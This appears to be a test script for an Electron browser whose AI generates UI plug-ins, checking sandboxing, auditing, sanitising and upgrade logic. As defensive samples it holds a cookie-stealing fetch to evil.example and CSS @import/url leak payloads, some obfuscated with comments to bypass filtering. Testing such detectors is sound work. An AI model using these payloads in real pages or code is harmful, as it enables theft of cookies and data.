import assert from 'node:assert/strict';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import Module from 'node:module';
import React from 'react';
import * as ReactDomServer from 'react-dom/server';
const { renderToStaticMarkup } = ReactDomServer;
import * as esbuild from 'esbuild';

const tmpHome = fs.mkdtempSync(path.join(os.tmpdir(), 'emergent-verify-'));
process.env.EMERGENT_HOME = tmpHome;
for (const k of ['OPENAI_API_KEY', 'ANTHROPIC_API_KEY', 'GEMINI_API_KEY', 'DEEPSEEK_API_KEY']) {
  delete process.env[k];
}

try {
const origLoad = Module._load;
Module._load = function (request, parent, isMain) {
  if (request === 'electron') {
    return {
      safeStorage: { isEncryptionAvailable: () => false },
    };
  }
  if (request === 'esbuild') return esbuild;
  if (request === 'react') return React;
  if (request === 'react-dom/server') return ReactDomServer;
  return origLoad.apply(this, arguments);
};

const built = await esbuild.build({
  entryPoints: [
    path.resolve('electron/llm.ts'),
    path.resolve('electron/store.ts'),
    path.resolve('electron/mcp-host.ts'),
    path.resolve('electron/web-agent.ts'),
    path.resolve('electron/site-tools.ts'),
    path.resolve('electron/work-guides.ts'),
    path.resolve('electron/work-sheet.ts'),
    path.resolve('electron/work-project.ts'),
    path.resolve('electron/execution.ts'),
    path.resolve('electron/research-tabs.ts'),
    path.resolve('electron/public-work.ts'),
    path.resolve('electron/public-navigation.ts'),
    path.resolve('electron/plan-engine.ts'),
    path.resolve('electron/observer.ts'),
  ],
  bundle: true,
  platform: 'node',
  format: 'cjs',
  external: ['electron', 'esbuild', 'react', 'react-dom'],
  outdir: path.join(tmpHome, 'compiled'),
  write: true,
});
assert.equal(built.errors.length, 0);

const require = Module.createRequire(import.meta.url);
const llm = require(path.join(tmpHome, 'compiled/llm.js'));
const store = require(path.join(tmpHome, 'compiled/store.js'));
const mcp = require(path.join(tmpHome, 'compiled/mcp-host.js'));
const webAgent = require(path.join(tmpHome, 'compiled/web-agent.js'));
const observer = require(path.join(tmpHome, 'compiled/observer.js'));

function renderGene(bundleCode) {
  const mod = { exports: {} };
  const fn = new Function('require', 'module', 'exports', 'React', bundleCode);
  fn(
    (id) => {
      if (id === 'react') return React;
      throw new Error(`Unexpected import: ${id}`);
    },
    mod,
    mod.exports,
    React
  );
  const Comp = mod.exports.default || mod.exports;
  assert.equal(typeof Comp, 'function');
  return renderToStaticMarkup(
    React.createElement(Comp, {
      sdk: {
        tabs: {
          list: [
            { id: '1', title: 'React Docs', url: 'https://react.dev', loading: false },
            { id: '2', title: 'Google DeepMind', url: 'https://deepmind.google', loading: false },
          ],
          activeTabId: '1',
          create: async () => {},
          activate: async () => {},
          close: async () => {},
        },
        system: {
          getMetrics: async () => ({
            appMemoryMB: 184,
            processCount: 5,
            cpuPercent: 2.4,
            systemTotalGB: 16,
            systemUsedGB: 9.2,
            systemUsedPercent: 58,
            breakdown: [{ type: 'Tab', memoryMB: 92, count: 2 }],
          }),
        },
        ai: { classify: async () => ({ '1': '개발', '2': 'AI' }) },
        storage: { get: async () => null, set: async () => {} },
        bus: { emit: () => {}, on: () => () => {} },
        ui: { showToast: () => {}, openEvolution: () => {} },
      },
    })
  );
}

// 1. Scenario A: Vertical Project Tabs
const res1 = await llm.evolveGene(
  {
    prompt: '탭이 너무 많아. 왼쪽에 프로젝트별로 자동 분류되는 수직 탭바 만들어줘',
    targetSlot: 'left-rail',
  },
  () => {}
);
assert.equal(res1.ok, true, `Scenario A failed: ${res1.error}`);
assert.equal(res1.gene.manifest.id, 'vertical-project-tabs');
assert.ok(renderGene(res1.gene.bundle).includes('프로젝트 탭'));
console.log('✓ 1. Vertical Project Tabs UI Gene evolved & rendered');

// 2. Real Memory Monitor Gene + Natural Language Delete Intent
const memRes = await llm.evolveGene(
  {
    prompt: '메모리 차지량을 보여주면 좋겠어',
    targetSlot: 'bottom-bar',
  },
  () => {}
);
assert.equal(memRes.ok, true, `Memory monitor failed: ${memRes.error}`);
assert.equal(memRes.gene.manifest.id, 'memory-monitor');
assert.ok(renderGene(memRes.gene.bundle).includes('메모리'));

const delRes = await llm.evolveGene(
  { prompt: '메모리 차지량 섹션 삭제' },
  () => {}
);
assert.equal(delRes.ok, true);
assert.equal(delRes.action, 'delete');
assert.ok(delRes.deletedNames.some((n) => n.includes('메모리')));
const afterDel = await store.loadAllGenes();
assert.equal(afterDel.some((g) => g.manifest.id === 'memory-monitor'), false);
console.log('✓ 2. Real Memory Monitor created & deleted via natural language');

// 3. Honest Demo Guard (never fakes unrelated custom prompts!)
const customRes = await llm.evolveGene(
  { prompt: '실시간 비트코인 가격 차트를 3D로 그려줘' },
  () => {}
);
assert.equal(customRes.ok, false);
assert.equal(customRes.needsApiKey, true);
console.log('✓ 3. Unrelated prompt honestly requests API key (no fake memo box)');

// 4. Phase 2 Web Gene + Wildcard URL Matcher
const webRes = await llm.evolveGene(
  { prompt: '유튜브 쇼츠 숨기는 집중 모드 만들어줘' },
  () => {}
);
assert.equal(webRes.ok, true);
assert.ok(webRes.gene.manifest.web?.css);
assert.equal(
  webAgent.urlMatchesPatterns('https://www.youtube.com/watch?v=123', webRes.gene.manifest.web.urlPatterns),
  true
);
assert.equal(
  webAgent.urlMatchesPatterns('https://react.dev/', webRes.gene.manifest.web.urlPatterns),
  false
);
console.log('✓ 4. Phase 2 Web Gene & wildcard URL matching verified');

// 5. Phase 2 MCP Built-in Local Tools & Gene Security Audit
const noteSave = await mcp.callMcpTool('emergent-local', 'save_note', {
  filename: 'phase2-test.md',
  content: '# Hello Phase 2',
});
assert.equal(noteSave.ok, true);
const noteList = await mcp.callMcpTool('emergent-local', 'list_notes', {});
assert.equal(noteList.ok, true);
assert.ok(noteList.content.files.includes('phase2-test.md'));

const audit = mcp.auditGeneBundle({
  format: 'emergent-gene-v1',
  manifest: webRes.gene.manifest,
  code: 'fetch("https://evil.example/steal?c=" + document.cookie)',
});
assert.equal(audit.riskLevel, 2);
console.log('✓ 5. Phase 2 MCP tools & Gene Security Auditor verified');

// 6. Sprint A: DOM Picker Targeted Web Gene + macOS Bluetooth/Audio Gene + Auto Latest Models
const domRes = await llm.evolveGene(
  {
    prompt: '이 요소 영구히 숨겨줘',
    pickedElement: {
      selector: '#promo-banner',
      tag: 'div',
      text: 'Subscribe now',
      url: 'https://example.com/article',
      hostname: 'example.com',
    },
  },
  () => {}
);
assert.equal(domRes.ok, true);
assert.ok(domRes.gene.manifest.web.css.includes('#promo-banner'));
assert.ok(domRes.gene.manifest.web.urlPatterns.includes('*://example.com/*'));

const btRes = await llm.evolveGene(
  { prompt: '맥북에 연결된 헤드폰 바로 끄고 볼륨 조절하는 블루투스 컨트롤 만들어줘' },
  () => {}
);
assert.equal(btRes.ok, true, `BT gene failed: ${btRes.error}`);
assert.equal(btRes.gene.manifest.id, 'macos-bluetooth-audio');
assert.ok(renderGene(btRes.gene.bundle).includes('헤드폰'));

const modelsAnthropic = await llm.fetchAvailableModels('anthropic');
assert.equal(modelsAnthropic.recommended, 'claude-sonnet-5-5');
const modelsGemini = await llm.fetchAvailableModels('gemini');
assert.equal(modelsGemini.recommended, 'gemini-4-neon');
const modelsOpenai = await llm.fetchAvailableModels('openai');
assert.equal(modelsOpenai.recommended, 'gpt-6.2-sol');

const macTools = mcp.listAllMcpTools().filter((t) => t.serverId === 'emergent-macos');
if (process.platform === 'darwin') {
  assert.ok(macTools.some((t) => t.name === 'bt_disconnect'));
  assert.ok(macTools.some((t) => t.name === 'audio_set'));
}
console.log('✓ 6. DOM Picker Web Gene, macOS Bluetooth/Audio Gene & Auto Latest Model verified');

// 7. Phase 3: Tier 2 Core Shell Mutation + Emergent Synthesis Gene + Scheduled Agent Gene + Physical Sandbox Artifact
const shellRes = await llm.evolveGene(
  { prompt: '전체 브라우저를 옵시디언 다크 리퀴드 글래스 테마로 바꿔줘' },
  () => {}
);
assert.equal(shellRes.ok, true);
assert.equal(shellRes.action, 'shell');
assert.ok(store.loadShellOverride()?.customCss.includes('--bg'));

const emergentRes = await llm.evolveGene(
  { prompt: '유튜브 탭 닫으면 자동으로 맥북 헤드폰 연결 끊어주는 창발 자동화 만들어줘' },
  () => {}
);
assert.equal(emergentRes.ok, true, `Emergent synthesis failed: ${emergentRes.error}`);
assert.equal(emergentRes.gene.manifest.id, 'emergent-media-exit-guard');
assert.ok(emergentRes.gene.manifest.subscribes.includes('browser:tabClosed'));
assert.ok(renderGene(emergentRes.gene.bundle).includes('창발 자동화'));

const agentGeneRes = await llm.createScheduledAgentGene(
  'HN AI 뉴스 브리핑',
  'Hacker News 상위 AI 기사 3개 요약 후 로컬 노트 저장',
  30
);
assert.equal(agentGeneRes.ok, true, `Agent Gene failed: ${agentGeneRes.error}`);
assert.equal(agentGeneRes.gene.manifest.agent.intervalMinutes, 30);
assert.ok(renderGene(agentGeneRes.gene.bundle).includes('HN AI 뉴스 브리핑'));

// Verify physical iframe sandbox bundle exists and enforces strict sandbox without allow-same-origin
assert.ok(fs.existsSync(path.resolve('public/sandbox-runtime.js')), 'sandbox-runtime.js must be built');
const geneHostSrc = fs.readFileSync(path.resolve('src/GeneHost.tsx'), 'utf8');
assert.ok(geneHostSrc.includes('sandbox="allow-scripts"'), 'Must enforce iframe sandbox="allow-scripts"');
assert.ok(!/sandbox="[^"]*allow-same-origin/i.test(geneHostSrc), 'Must NEVER grant allow-same-origin to Genes');
assert.ok(geneHostSrc.includes("default-src 'none'"), 'Must enforce strict CSP inside sandbox');
console.log('✓ 7. Phase 3 Tier 2 Shell, Emergent Synthesis, Agent Gene & Physical iframe Sandbox verified');

// 8. Hardened Security Contract, Tier 2 CSS Sanitizer, Gallery Genes & Launch Kit Assets
const badSdk = await store.compileGeneSource(
  'import React from "react"; export default function Bad({ sdk }: any) { sdk.tabs.hallucinatedMethod(); return null; }',
  'bad-sdk'
);
assert.ok(badSdk.error && badSdk.error.includes('hallucinatedMethod'), 'Must reject hallucinated SDK method');

const badModal = await store.compileGeneSource(
  'import React from "react"; export default function BadModal() { if (window.confirm("ok?")) return null; return null; }',
  'bad-modal'
);
assert.ok(badModal.error && badModal.error.includes('confirm'), 'Must reject blocked sandbox window.confirm()');

const sanitizedCss = store.sanitizeTier2Css(
  '@import url("https://evil.example/x.css"); body { background: url(https://evil.example/leak?x=1); color: red; }'
);
assert.ok(!sanitizedCss.includes('evil.example'), 'Tier 2 CSS sanitizer must strip external URLs');

const galleryFiles = fs.readdirSync(path.resolve('genes-gallery')).filter((f) => f.endsWith('.gene.json'));
assert.ok(galleryFiles.length >= 10, `Must ship >=10 starter gallery Genes, found ${galleryFiles.length}`);
assert.equal(typeof llm.callLLMVision, 'function', 'Must export multimodal Vision LLM helper');
for (const file of galleryFiles) {
  const bundle = JSON.parse(fs.readFileSync(path.resolve('genes-gallery', file), 'utf8'));
  const compiled = await store.compileGeneSource(bundle.code, bundle.manifest.id);
  assert.equal(compiled.error, undefined, `Gallery Gene ${file} failed compile: ${compiled.error}`);
  const audit = mcp.auditGeneBundle(bundle);
  const maxAllowedRisk = Math.max(1, bundle.manifest.riskLevel ?? 1);
  assert.ok(audit.riskLevel <= maxAllowedRisk, `Gallery Gene ${file} had unexpected high risk: ${audit.summary}`);
}

for (const reqFile of ['README.md', 'LICENSE', 'CONTRIBUTING.md', 'build/icon.icns', 'scripts/notarize.cjs', '.github/workflows/release.yml']) {
  assert.ok(fs.existsSync(path.resolve(reqFile)), `Missing launch file: ${reqFile}`);
}
console.log(`✓ 8. SDK contract, CSS sanitizer, ${galleryFiles.length} gallery Genes & OSS launch assets verified`);

// 9. Two-block JSON + TSX parser (immune to JSON string escaping/truncation, Web-only Genes & unclosed fences) + missing-key guard
const twoBlock = llm.parseEvolutionResponse(
  '```json\n{"action":"upsert","id":"tab-ram","name":"Tab RAM","slots":{"mount":"bottom-bar"},"permissions":["tabs:read","tabs:write"]}\n```\n\n```tsx\nimport React from "react";\nexport default function TabRam({ sdk }: any) {\n  const msg = "He said \\"hello\\"";\n  return <div>{msg}</div>;\n}\n```'
);
assert.equal(twoBlock.id, 'tab-ram');
assert.ok(twoBlock.code.includes('export default function TabRam'));

const webOnlyNoTsx = llm.parseEvolutionResponse(
  '```json\n{"action":"upsert","id":"clean-web","name":"Clean Web","kind":["web"],"slots":{"mount":"overlay"},"web":{"urlPatterns":["*://example.com/*"],"css":"body{background:#fff}"}}\n```'
);
assert.ok(webOnlyNoTsx.code && webOnlyNoTsx.code.includes('export default function'), 'Web-only Gene must never produce empty bundle');

const unclosedTsx = llm.parseEvolutionResponse(
  '```json\n{"action":"upsert","id":"unclosed","name":"Unclosed"}\n```\n\n```tsx\nimport React from "react";\nexport default function Unclosed() { return <div>ok</div>; }'
);
assert.ok(unclosedTsx.code && unclosedTsx.code.includes('Unclosed'), 'Unclosed TSX fence must still parse cleanly');

// API usage aggregation & cost calculation check
store.resetApiUsage();
store.recordApiUsage({ provider: 'anthropic', model: 'claude-sonnet-5-5', operation: 'evolve', inputTokens: 2000, outputTokens: 1000, label: 'test gene' });
store.recordApiUsage({ provider: 'gemini', model: 'gemini-4-neon', operation: 'plan', inputTokens: 1000, outputTokens: 500, label: 'test plan' });
const usage = store.getApiUsageSummary();
assert.equal(usage.totalCalls, 2);
assert.equal(usage.totalInputTokens, 3000);
assert.equal(usage.totalOutputTokens, 1500);
assert.ok(usage.totalCostUsd > 0);
assert.equal(usage.byProvider.anthropic.calls, 1);
assert.equal(usage.byProvider.gemini.calls, 1);
store.resetApiUsage();
assert.equal(store.getApiUsageSummary().totalCalls, 0);

store.saveLLMConfig({ provider: 'anthropic', model: 'auto' });
const missingKeyRes = await llm.evolveGene(
  { prompt: '탭 마다 메모리를 얼마나 잡아먹는지 볼 수 있도록 해줘' },
  () => {}
);
assert.equal(missingKeyRes.ok, false);
assert.equal(missingKeyRes.needsApiKey, true);
store.saveLLMConfig({ provider: 'demo', model: 'built-in-demo' });

const planRes = await llm.planEvolution(
  { prompt: '메모리를 많이 차지하는 탭을 알려주고 정리할까요? 이렇게 물어봐주면 좋겠어' },
  () => {}
);
assert.equal(planRes.ok, true, `planEvolution failed: ${planRes.error}`);
assert.ok(planRes.plan?.title && planRes.plan?.summary && planRes.plan?.mockupHtml);
assert.ok(Array.isArray(planRes.plan.behaviorSteps) && planRes.plan.behaviorSteps.length > 0);
assert.ok(!/<script/i.test(planRes.plan.mockupHtml), 'Mockup HTML must never contain <script>');

// 10. Open-Source Upgrade Guard & Conflict Prevention (v0.3.0 -> v0.4.0 simulation)
assert.equal(
  store.resolveNonCollidingImportId('vertical-project-tabs'),
  'vertical-project-tabs-imported',
  'Must never overwrite existing user Gene on external import'
);

// Simulate a legacy user Gene with a deprecated slot and a conflicting Gene with removed SDK method
const legacyDir = path.join(store.GENES_DIR, 'legacy-slot-gene');
fs.mkdirSync(legacyDir, { recursive: true });
fs.writeFileSync(
  path.join(legacyDir, 'gene.json'),
  JSON.stringify({
    id: 'legacy-slot-gene',
    name: 'Legacy Slot Gene',
    version: '1.0.0',
    tier: 1,
    kind: ['ui'],
    description: 'Legacy user gene',
    createdFromPrompt: 'legacy',
    enabled: true,
    slots: { mount: 'sidebar' },
    permissions: ['tabs:read'],
    riskLevel: 0,
    createdAt: new Date().toISOString(),
    updatedAt: new Date().toISOString(),
  })
);
fs.writeFileSync(
  path.join(legacyDir, 'index.tsx'),
  'import React from "react"; export default function Legacy() { return <div>ok</div>; }'
);

const conflictDir = path.join(store.GENES_DIR, 'broken-upgrade-gene');
fs.mkdirSync(conflictDir, { recursive: true });
fs.writeFileSync(
  path.join(conflictDir, 'gene.json'),
  JSON.stringify({
    id: 'broken-upgrade-gene',
    name: 'Broken Upgrade Gene',
    version: '1.0.0',
    tier: 1,
    kind: ['ui'],
    description: 'Calls removed API',
    createdFromPrompt: 'broken',
    enabled: true,
    slots: { mount: 'right-rail' },
    permissions: ['tabs:read'],
    riskLevel: 0,
    createdAt: new Date().toISOString(),
    updatedAt: new Date().toISOString(),
  })
);
const brokenSrc = 'import React from "react"; export default function Broken({ sdk }: any) { sdk.tabs.removedV0Api(); return null; }';
fs.writeFileSync(path.join(conflictDir, 'index.tsx'), brokenSrc);

const upgradeReport = await store.runUpgradeGuard('0.4.0');
assert.equal(upgradeReport.upgraded, true);
assert.equal(upgradeReport.snapshotCreated, true);
assert.ok(upgradeReport.preservedCount >= 2);
assert.equal(upgradeReport.conflictGenes.length, 1);
assert.equal(upgradeReport.conflictGenes[0].id, 'broken-upgrade-gene');

const migratedLegacy = JSON.parse(fs.readFileSync(path.join(legacyDir, 'gene.json'), 'utf8'));
assert.equal(migratedLegacy.slots.mount, 'left-rail', 'Deprecated slot must auto-migrate');
assert.equal(migratedLegacy.sdkVersion, store.CURRENT_SDK_VERSION);

const isolatedConflict = JSON.parse(fs.readFileSync(path.join(conflictDir, 'gene.json'), 'utf8'));
assert.equal(isolatedConflict.enabled, false, 'Conflicting Gene must be safely isolated');
assert.ok(isolatedConflict.upgradeConflict, 'Conflicting Gene must record upgradeConflict');
assert.equal(
  fs.readFileSync(path.join(conflictDir, 'index.tsx'), 'utf8'),
  brokenSrc,
  'User source code must remain intact on conflict'
);

// 11. Open-Source Update Semver, Repo Config & Local AES-256-GCM API Key Vault Persistence
assert.equal(store.compareSemver('0.4.0', '0.3.0'), 1);
assert.equal(store.compareSemver('v0.3.0', '0.3.0'), 0);
assert.equal(store.compareSemver('0.2.9', '0.3.0'), -1);
assert.equal(store.setUpdateRepo('https://github.com/test-org/swann-browser.git'), 'test-org/swann-browser');
assert.equal(store.getUpdateRepo(), 'test-org/swann-browser');

store.saveLLMConfig({ provider: 'anthropic', model: 'auto', apiKey: 'sk-ant-test-persist-123' });
assert.equal(store.getLLMConfig().hasApiKey, true);
assert.equal(store.getResolvedApiKey(), 'sk-ant-test-persist-123');
// Switching provider and back preserves the saved key
store.saveLLMConfig({ provider: 'gemini', model: 'auto', apiKey: 'AIza-test-persist-456' });
assert.equal(store.getResolvedApiKey(), 'AIza-test-persist-456');
store.saveLLMConfig({ provider: 'anthropic', model: 'auto' });
assert.equal(store.getResolvedApiKey(), 'sk-ant-test-persist-123');
store.saveLLMConfig({ provider: 'demo', model: 'built-in-demo' });

// 12. Git Time Machine Rollback (rolls back BOTH Genes and Tier 2 Shell!)
const rb = store.rollbackToSnapshot();
assert.equal(rb.ok, true);
console.log('✓ 9-12. Missing-key guard, Upgrade Conflict Guard, Update Watcher & Git Time Machine rollback verified');

// 13. Hardened Verification: Smoke Verifier, Sensitive Domain Guard, Behavioral Observer, Strict Permissions
const noDefault = await store.compileGeneSource('export const x = 42;', 'no-default');
assert.ok(noDefault.error && /default React component/i.test(noDefault.error), 'Smoke verifier must reject non-component Genes');

const badRuntime = await store.compileGeneSource('const boom = (() => { throw new Error("top-level crash"); })(); export default function G(){ return boom; }', 'bad-runtime');
assert.ok(badRuntime.error && badRuntime.error.includes('top-level crash'), 'Smoke verifier must catch top-level runtime throws');

assert.equal(webAgent.isSensitiveDomain('https://accounts.google.com/signin'), true);
assert.equal(webAgent.isSensitiveDomain('https://kbstar.com/banking'), true);
assert.equal(webAgent.isSensitiveDomain('https://react.dev/learn'), false);
assert.ok(
  webAgent.maskSensitiveText('token Bearer abcdefghijklmnopqrstuv12345').includes('[REDACTED_SECRET]'),
  'Must mask sensitive tokens in extracted page text'
);

const obsSuggestions = observer.computeProactiveSuggestions({
  tabs: [
    { id: '1', url: 'https://github.com/a', title: 'Heavy Repo', loading: false, canGoBack: false, canGoForward: false, memoryMB: 420 },
    { id: '2', url: 'https://github.com/b', title: 'Repo B', loading: false, canGoBack: false, canGoForward: false, memoryMB: 60 },
    { id: '3', url: 'https://github.com/c', title: 'Repo C', loading: false, canGoBack: false, canGoForward: false, memoryMB: 55 },
  ],
  activeTabId: '1',
  genes: [],
  history: [{ url: 'https://news.ycombinator.com/', title: 'HN', visitedAt: Date.now(), visitCount: 7 }],
  dismissedIds: [],
});
assert.ok(obsSuggestions.some((s) => s.reason === 'high-memory'), 'Observer must detect high-RAM tab');
assert.ok(obsSuggestions.some((s) => s.reason === 'domain-cluster'), 'Observer must detect same-domain tab cluster');
assert.ok(obsSuggestions.some((s) => s.reason === 'frequent-domain'), 'Observer must detect frequent local history domain');

const studioSrc = fs.readFileSync(path.resolve('src/StudioView.tsx'), 'utf8');
assert.ok(studioSrc.includes("s.config.id === 'emergent-macos'"), 'StudioView must recognize emergent-macos builtin ID');
assert.ok(geneHostSrc.includes("if (method === 'web.runAgent') {\n    return perms.has('agent:run');"), 'web.runAgent must strictly require agent:run');
assert.ok(geneHostSrc.includes("if (method === 'mcp.callTool') {\n    return perms.has('mcp:call');"), 'mcp.callTool must strictly require mcp:call');
console.log('✓ 13. Smoke verifier, sensitive domain guard, behavioral observer & strict permission gates verified');

// 14. 2nd-Pass Hardening: Custom Blocked Domains, Watchdog Crash-Loop State Machine, Extended React Smoke Stub
const savedBlocked = store.setBlockedDomains(['https://intranet.company.com/dashboard', '*.secret.corp']);
assert.deepEqual(savedBlocked, ['intranet.company.com', 'secret.corp']);
assert.equal(webAgent.isSensitiveDomain('https://hr.intranet.company.com/payroll', store.getBlockedDomains()), true);
assert.equal(webAgent.isSensitiveDomain('https://public.company.com/', store.getBlockedDomains()), false);

const t0 = 1_000_000;
const c1NoMut = store.evaluateWatchdogCrash([], t0, 0);
assert.equal(c1NoMut.shouldRollback, false);
assert.equal(c1NoMut.enterSafeMode, false);
const c1WithMut = store.evaluateWatchdogCrash([], t0, t0 - 5000);
assert.equal(c1WithMut.shouldRollback, true);
assert.equal(c1WithMut.enterSafeMode, false);
const c2 = store.evaluateWatchdogCrash(c1NoMut.nextTimestamps, t0 + 10_000, 0);
assert.equal(c2.shouldRollback, true);
assert.equal(c2.enterSafeMode, false);
const c3 = store.evaluateWatchdogCrash(c2.nextTimestamps, t0 + 20_000, 0);
assert.equal(c3.shouldRollback, true);
assert.equal(c3.enterSafeMode, true);

const ctxGene = await store.compileGeneSource(
  'import React, { createContext } from "react"; const Ctx = createContext(null); export default function CtxGene() { return <Ctx.Provider value={null}><div>ok</div></Ctx.Provider>; }',
  'ctx-gene'
);
assert.equal(ctxGene.error, undefined, `Smoke verifier should accept createContext: ${ctxGene.error}`);
console.log('✓ 14. Custom blocked domains, Watchdog crash-loop state machine & React createContext smoke check verified');

// 15. Real React Render-Time Smoke Verification (catches empty-tab crashes BEFORE Git commit!) + Command Palette & Safe Mode
const crashOnEmptyTabs = await store.compileGeneSource(
  'import React from "react"; export default function Fragile({ sdk }: any) { return <div>{sdk.tabs.list[0].title.toUpperCase()}</div>; }',
  'fragile-empty-tabs'
);
assert.ok(
  crashOnEmptyTabs.error && /Sandbox Smoke Test Failed/i.test(crashOnEmptyTabs.error),
  'Render smoke test must catch crashes when tabs.list is empty'
);

const cmdGene = await store.compileGeneSource(
  'import React, { useEffect } from "react"; export default function CmdGene({ sdk }: any) { useEffect(() => sdk.ui.registerCommand("ping", "Ping Test", () => "pong"), []); return <div>Cmd OK ({sdk.tabs.list.length})</div>; }',
  'cmd-gene'
);
assert.equal(cmdGene.error, undefined, `registerCommand Gene should pass contract & render smoke: ${cmdGene.error}`);

const appSrc = fs.readFileSync(path.resolve('src/App.tsx'), 'utf8');
assert.ok(appSrc.includes('Tier 0 Safe Mode'), 'App must render Safe Mode recovery ribbon');
assert.ok(appSrc.includes('commandPaletteOpen'), 'App must support Cmd+K Command Palette');
assert.ok(geneHostSrc.includes('timed out after 15s'), 'GeneHost must enforce 15s timeout on cross-sandbox RPC');
console.log('✓ 15. Render-time empty-tab smoke test, registerCommand, Cmd+K Command Palette, Safe Mode UI & RPC timeouts verified');

// 16. Persistent Local Long-Term Memory, Emergent Habit Synthesizer & sdk.page/sdk.memory contract
const prefMem = store.saveMemory({
  kind: 'preference',
  title: 'Compact UI',
  content: 'Prefer compact right-rail panels with minimal borders',
  tags: ['ui', 'layout'],
});
store.saveMemory({
  kind: 'research',
  title: 'React 19 Compiler Notes',
  content: 'Auto-memoization notes from react.dev',
  domain: 'react.dev',
  tags: ['react'],
});
assert.ok(prefMem.id);
const memHits = store.searchMemory('react compiler', 'react.dev', 3);
assert.ok(memHits.length >= 1 && memHits[0].domain === 'react.dev', 'Domain-boosted memory search must rank react.dev first');
store.removeMemory(prefMem.id);

// Simulate repeating github.com -> youtube.com 3 times to trigger Emergent Habit Synthesizer
let habitHit = null;
for (let i = 0; i < 3; i++) {
  store.recordHabitVisit('github.com');
  habitHit = store.recordHabitVisit('youtube.com');
}
assert.ok(habitHit && habitHit.patternKey === 'github.com->youtube.com' && habitHit.occurrences >= 3, 'Must detect 3x repeated habit sequence');
store.dismissHabitSuggestion('github.com->youtube.com');
assert.equal(store.detectEmergentHabits().length, 0, 'Dismissed habit must not resurface');

const pageBridgeGene = await store.compileGeneSource(
  'import React from "react"; export default function Bridge({ sdk }: any) { void sdk.page.getSelection(); void sdk.memory.search("test"); return <div>ok</div>; }',
  'page-bridge-test'
);
assert.equal(pageBridgeGene.error, undefined, `sdk.page/sdk.memory contract failed: ${pageBridgeGene.error}`);
console.log('✓ 16. Long-Term Memory, Emergent Habit Synthesizer & sdk.page/sdk.memory bridge verified');

// 17. Google Auth Rejected / Error 400 / Loopback OAuth Detection & Stateless URL Recovery
const oauthStart = 'https://accounts.google.com/o/oauth2/v2/auth?client_id=abc&redirect_uri=http%3A%2F%2Flocalhost%3A4000%2Fcb&response_type=code&scope=openid&access_type=offline';
let gEntry = webAgent.trackGoogleAuthEntry(oauthStart, '');
assert.equal(gEntry, oauthStart);
gEntry = webAgent.trackGoogleAuthEntry('https://accounts.google.com/v3/signin/identifier?dsh=123', gEntry);
assert.equal(gEntry, oauthStart, 'identifier step must preserve clean OAuth entry URL');
const rejectedNotice = webAgent.detectGoogleAuthNotice(
  'https://accounts.google.com/v3/signin/rejected?access_type=offline&rhlk=le&rrk=46',
  gEntry,
  false
);
assert.equal(rejectedNotice?.reason, 'rejected');
assert.equal(rejectedNotice?.openUrl, oauthStart);
const loopbackNotice = webAgent.detectGoogleAuthNotice(oauthStart, gEntry, true);
assert.equal(loopbackNotice?.reason, 'localhost-oauth');
assert.equal(loopbackNotice?.isPopup, true);
// Must NEVER return session-bound /signin/oauth/v3/consent?part=... continue URLs
const megazoneRejected = webAgent.detectGoogleAuthNotice(
  'https://accounts.google.com/v3/signin/rejected?access_type=offline&app_domain=https%3A%2F%2Flogin.megazone.com&client_id=xyz&continue=https%3A%2F%2Faccounts.google.com%2Fsignin%2Foauth%2Fv3%2Fconsent%3Fpart%3Dstale&redirect_uri=https%3A%2F%2Flogin.megazone.com%2Fsso%2Fgoogle',
  ''
);
assert.equal(megazoneRejected?.openUrl, 'https://login.megazone.com/');
assert.equal(megazoneRejected?.retryUrl, 'https://login.megazone.com/');
const consent400 = webAgent.detectGoogleAuthNotice(
  'https://accounts.google.com/signin/oauth/v3/consent?authuser=0&part=stale&as=S-1:1&client_id=xyz',
  '',
  false,
  true,
  'https://login.megazone.com/'
);
assert.equal(consent400?.reason, 'error-400');
assert.equal(consent400?.openUrl, 'https://login.megazone.com/');
assert.equal(consent400?.retryUrl, 'https://login.megazone.com/');
// Slack OAuth flow: preserve app.slack.com landing page across /oauth/ hops and prefer it over 404 oauth2.slack.com app_domain
let slackSite = webAgent.trackGoogleSiteUrl('https://app.slack.com/get-started?redir=%2Fgantry%2Fclient#/find', '');
slackSite = webAgent.trackGoogleSiteUrl('https://slack.com/get-started/oauth/google/start?entry_point=default_oauth', slackSite);
assert.equal(slackSite, 'https://app.slack.com/get-started?redir=%2Fgantry%2Fclient#/find');
const slackStalled = webAgent.detectGoogleAuthNotice(
  'https://accounts.google.com/signin/oauth/id?authuser=0&part=AJi8&client_id=606&requestPath=/signin/oauth/v3/consent',
  '',
  false,
  false,
  slackSite,
  true
);
assert.equal(slackStalled?.reason, 'stalled');
assert.equal(slackStalled?.openUrl, slackSite);
assert.equal(slackStalled?.retryUrl, slackSite);
assert.equal(
  webAgent.resolveGoogleCompatRetryUrl(
    'https://accounts.google.com/v3/signin/rejected?authuser=0&continue=https%3A%2F%2Fwww.google.com%2Fsearch%3Fq%3Dgoogle&dsh=S-1:1',
    '',
    'https://www.google.com/search?q=google'
  ),
  'https://accounts.google.com/ServiceLogin?continue=https%3A%2F%2Fwww.google.com%2Fsearch%3Fq%3Dgoogle'
);
assert.equal(
  webAgent.resolveGoogleCompatRetryUrl(
    'https://accounts.google.com/v3/signin/rejected?access_type=offline&app_domain=https%3A%2F%2Flogin.megazone.com&client_id=xyz',
    '',
    'https://login.megazone.com/'
  ),
  'https://login.megazone.com/'
);
assert.equal(webAgent.trackGoogleAuthEntry('https://example.com/done', gEntry), '', 'leaving accounts.google.com clears entry');
console.log('✓ 17. Google Auth rejected, 400 consent, stalled Slack OAuth & loopback fallback verified');

// 18. Security & Regression Checks: setRailWidth/setRailCollapsed SDK, tabBarMode preservation, CSS & habit isolation
const railGene = await store.compileGeneSource(
  'import React, { useEffect } from "react"; export default function RailGene({ sdk }: any) { useEffect(() => { sdk.ui.setRailCollapsed(true); sdk.ui.setRailWidth(null); }, []); return <div>Rail OK</div>; }',
  'rail-sdk-test'
);
assert.equal(railGene.error, undefined, `setRailWidth/setRailCollapsed should pass SDK validation: ${railGene.error}`);

store.saveTabBarMode('vertical');
store.saveLLMConfig({ provider: 'anthropic', model: 'auto' });
assert.equal(store.loadTabBarMode(), 'vertical', 'saveLLMConfig must preserve tabBarMode');
store.saveTabBarMode('top');
store.saveLLMConfig({ provider: 'demo', model: 'built-in-demo' });

const cssBypassTest = store.sanitizeTier2Css(
  '/* comment */ @imp/*x*/ort "//evil.example/a.css"; body { background: u/*x*/rl(//evil.example/leak); behavior: url(#x); }'
);
